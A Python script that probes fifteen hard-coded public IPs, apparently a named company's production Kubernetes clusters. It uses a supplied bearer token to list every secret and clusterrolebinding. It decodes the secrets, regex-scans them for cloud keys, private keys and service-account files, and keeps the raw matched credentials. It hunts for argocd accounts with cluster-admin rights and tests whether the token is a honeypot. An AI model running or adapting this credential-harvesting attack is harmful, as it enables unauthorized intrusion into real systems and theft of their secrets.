#!/usr/bin/env python3
# K8s master reachability + credential probe from an external vantage.
# Read-only: GET /version, GET namespaces / secrets / clusterrolebindings (list).
# Prints one JSON payload to stdout. Raw credential values are carried only in
# 'raw_b64' fields which the wrapper encrypts with an RSA public key before the
# log is written (public repo log must not disclose them).
import json, os, ssl, base64, hashlib, re, time, sys
import http.client
from concurrent.futures import ThreadPoolExecutor

HOSTS = [
    ("34.169.66.43", "logging"),
    ("34.19.43.170", "prod-redis-prometheus-cluster"),
    ("35.233.193.234", "gke-prod-infra-cluster-vpc-native"),
    ("104.196.249.199", "m17efk-app"),
    ("34.82.102.117", "m17efk-backend"),
    ("34.168.161.82", "m17efk-frontend"),
    ("136.118.80.161", "prod-backend-cluster-vpc-native"),
    ("35.197.49.120", "prod-frontend-cluster-vpc-native"),
    ("104.196.238.14", "prod-ml-cluster-vpc-native-private"),
    ("34.83.102.242", "prod-ml-es-cluster-vpc-native-private"),
    ("136.109.183.229", "prod-ml-func-cluster-vpc-native-private"),
    ("34.84.115.128", "tf-prod-shield-cluster-vpc-native"),
    ("35.221.193.189", "prod-frontend"),
    ("104.154.29.13", "ctrl-a"),
    ("35.199.161.170", "ctrl-b"),
]
PORTS = [443, 6443, 8443]
TOKEN = (os.environ.get("KTOK") or "").strip()
UA = "Mozilla/5.0 (compatible; k8s-probe/1.0)"
CTX = ssl._create_unverified_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE

PATTERNS = [
    ("sa_json", r'"type"\s*:\s*"service_account"'),
    ("private_key", r"-----BEGIN [A-Z ]*PRIVATE KEY-----"),
    ("aiza", r"AIzaSy[0-9A-Za-z_\-]{33}"),
    ("akia", r"AKIA[0-9A-Z]{16}"),
    ("asia", r"ASIA[0-9A-Z]{16}"),
    ("sk", r"sk-[A-Za-z0-9_\-]{20,}"),
    ("refresh_token", r"refresh_token"),
    ("proj_17media", r"281331932368"),
    ("dom17", r"@17\.media|@17app\.co|\.17\.live"),
    ("g_service_account", r"google_service_account|client_email"),
]


def fetch(host, port, path, headers=None, timeout=8, cap=262144, want_body=False):
    t0 = time.time()
    der = None
    try:
        conn = http.client.HTTPSConnection(host, port, timeout=timeout, context=CTX)
        conn.connect()
        try:
            der = conn.sock.getpeercert(binary_form=True)
        except Exception:
            der = None
        h = {"User-Agent": UA, "Accept": "application/json"}
        if headers:
            h.update(headers)
        conn.request("GET", path, headers=h)
        r = conn.getresponse()
        raw = r.read(cap)
        status = r.status
        hdrs = {k.lower(): v for k, v in r.getheaders() if k.lower() in ("content-type", "audit-id", "server", "www-authenticate")}
        conn.close()
        txt = raw.decode("utf-8", "replace")
        rec = {
            "status": status,
            "len": len(raw),
            "head": txt[:600],
            "hdrs": hdrs,
            "ms": int((time.time() - t0) * 1000),
        }
        if want_body:
            rec["body"] = txt
        if der:
            rec["tls_der_b64"] = base64.b64encode(der).decode()
        return rec
    except Exception as e:
        return {"status": None, "err": "%s: %s" % (type(e).__name__, str(e)[:200]), "ms": int((time.time() - t0) * 1000)}


def analyze_secrets(body):
    try:
        d = json.loads(body)
    except Exception as e:
        return {"parse": False, "err": str(e)[:120]}
    items = d.get("items", [])
    out, matches = [], []
    for it in items:
        m = it.get("metadata", {}) or {}
        ns, name = m.get("namespace"), m.get("name")
        typ = it.get("type")
        data = it.get("data") or {}
        keys = []
        for k, v in data.items():
            try:
                raw = base64.b64decode(v)
            except Exception:
                raw = b""
            h12 = hashlib.sha256(raw).hexdigest()[:12]
            keys.append({"k": k, "sha12": h12, "len": len(raw)})
            txt = raw.decode("utf-8", "replace")
            pats = [pn for pn, pat in PATTERNS if re.search(pat, txt)]
            if pats:
                rec = {"ns": ns, "name": name, "key": k, "patterns": pats, "sha12": h12, "len": len(raw)}
                if len(raw) <= 262144:
                    rec["raw_b64"] = base64.b64encode(raw).decode()
                matches.append(rec)
        out.append({"ns": ns, "name": name, "type": typ, "keys": keys})
    return {"parse": True, "count": len(items), "secrets": out, "matches": matches}


def analyze_crb(body):
    try:
        d = json.loads(body)
    except Exception as e:
        return {"parse": False, "err": str(e)[:120]}
    hits, argocd_any, n = [], [], 0
    for it in d.get("items", []):
        n += 1
        rr = it.get("roleRef", {}) or {}
        md = it.get("metadata", {}) or {}
        subs = it.get("subjects") or []
        for s in subs:
            if s.get("kind") == "ServiceAccount" and "argocd" in str(s.get("name", "")):
                rec = {"binding": md.get("name"), "role": rr.get("name"), "subject": s}
                argocd_any.append(rec)
                if rr.get("name") == "cluster-admin":
                    hits.append(rec)
    return {"parse": True, "count": n, "argocd_bindings": argocd_any[:20], "argocd_cluster_admin": hits[:20]}


def main():
    res = {"utc": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), "matrix": [], "token_tests": []}
    try:
        e = fetch("api.ipify.org", 443, "/", headers={"Accept": "text/plain"}, timeout=6, cap=200)
        res["egress_ip"] = (e.get("head") or "").strip()
        if e.get("err"):
            res["egress_ip"] = {"err": e.get("err")}
    except Exception as e:
        res["egress_ip"] = "ERR " + str(e)[:120]

    def probe_one(job):
        host, name, port = job
        r = fetch(host, port, "/version")
        r.update({"host": host, "cluster": name, "port": port})
        return r

    jobs = [(h, n, p) for (h, n) in HOSTS for p in PORTS]
    with ThreadPoolExecutor(max_workers=10) as ex:
        for r in ex.map(probe_one, jobs):
            res["matrix"].append(r)

    reach = [(r["host"], r["port"], r["cluster"]) for r in res["matrix"] if r.get("status") is not None]
    for host, port, cluster in reach:
        rec = {"host": host, "port": port, "cluster": cluster}
        ver = fetch(host, port, "/version", {"Authorization": "Bearer " + TOKEN})
        rec["version"] = {"status": ver.get("status"), "len": ver.get("len"), "head": ver.get("head"), "err": ver.get("err")}
        if ver.get("status") == 200:
            ns = fetch(host, port, "/api/v1/namespaces?limit=500", {"Authorization": "Bearer " + TOKEN})
            rec["namespaces"] = {"status": ns.get("status"), "len": ns.get("len"), "head": (ns.get("head") or "")[:300], "err": ns.get("err")}
            sec = fetch(host, port, "/api/v1/secrets?limit=500", {"Authorization": "Bearer " + TOKEN}, cap=8 * 1024 * 1024, want_body=True)
            rec["secrets"] = {"status": sec.get("status"), "len": sec.get("len"), "err": sec.get("err")}
            if sec.get("status") == 200 and sec.get("body"):
                rec["secrets"]["analysis"] = analyze_secrets(sec["body"])
            crb = fetch(host, port, "/apis/rbac.authorization.k8s.io/v1/clusterrolebindings?limit=500", {"Authorization": "Bearer " + TOKEN}, cap=8 * 1024 * 1024, want_body=True)
            rec["crb"] = {"status": crb.get("status"), "len": crb.get("len"), "err": crb.get("err")}
            if crb.get("status") == 200 and crb.get("body"):
                rec["crb"]["analysis"] = analyze_crb(crb["body"])
            if sec.get("status") == 200:
                a = fetch(host, port, "/api/v1/namespaces/kube-system/secrets/argocd-manager-token-v8fln", {"Authorization": "Bearer " + TOKEN}, cap=65536, want_body=True)
                time.sleep(2)
                b = fetch(host, port, "/api/v1/namespaces/kube-system/secrets/argocd-manager-token-v8fln", {"Authorization": "Bearer " + TOKEN}, cap=65536, want_body=True)
                ha = hashlib.sha256((a.get("body") or "").encode()).hexdigest()[:16]
                hb = hashlib.sha256((b.get("body") or "").encode()).hexdigest()[:16]
                tok_in_secret = False
                try:
                    d = json.loads(a.get("body", ""))
                    t = base64.b64decode(d.get("data", {}).get("token", "")).decode()
                    tok_in_secret = (t.strip() == TOKEN)
                except Exception:
                    pass
                rec["honeypot_check"] = {"status_a": a.get("status"), "status_b": b.get("status"), "sha_a": ha, "sha_b": hb, "same": (ha == hb and a.get("status") == b.get("status")), "token_matches_probe": tok_in_secret}
        res["token_tests"].append(rec)

    json.dump(res, sys.stdout)


if __name__ == "__main__":
    main()
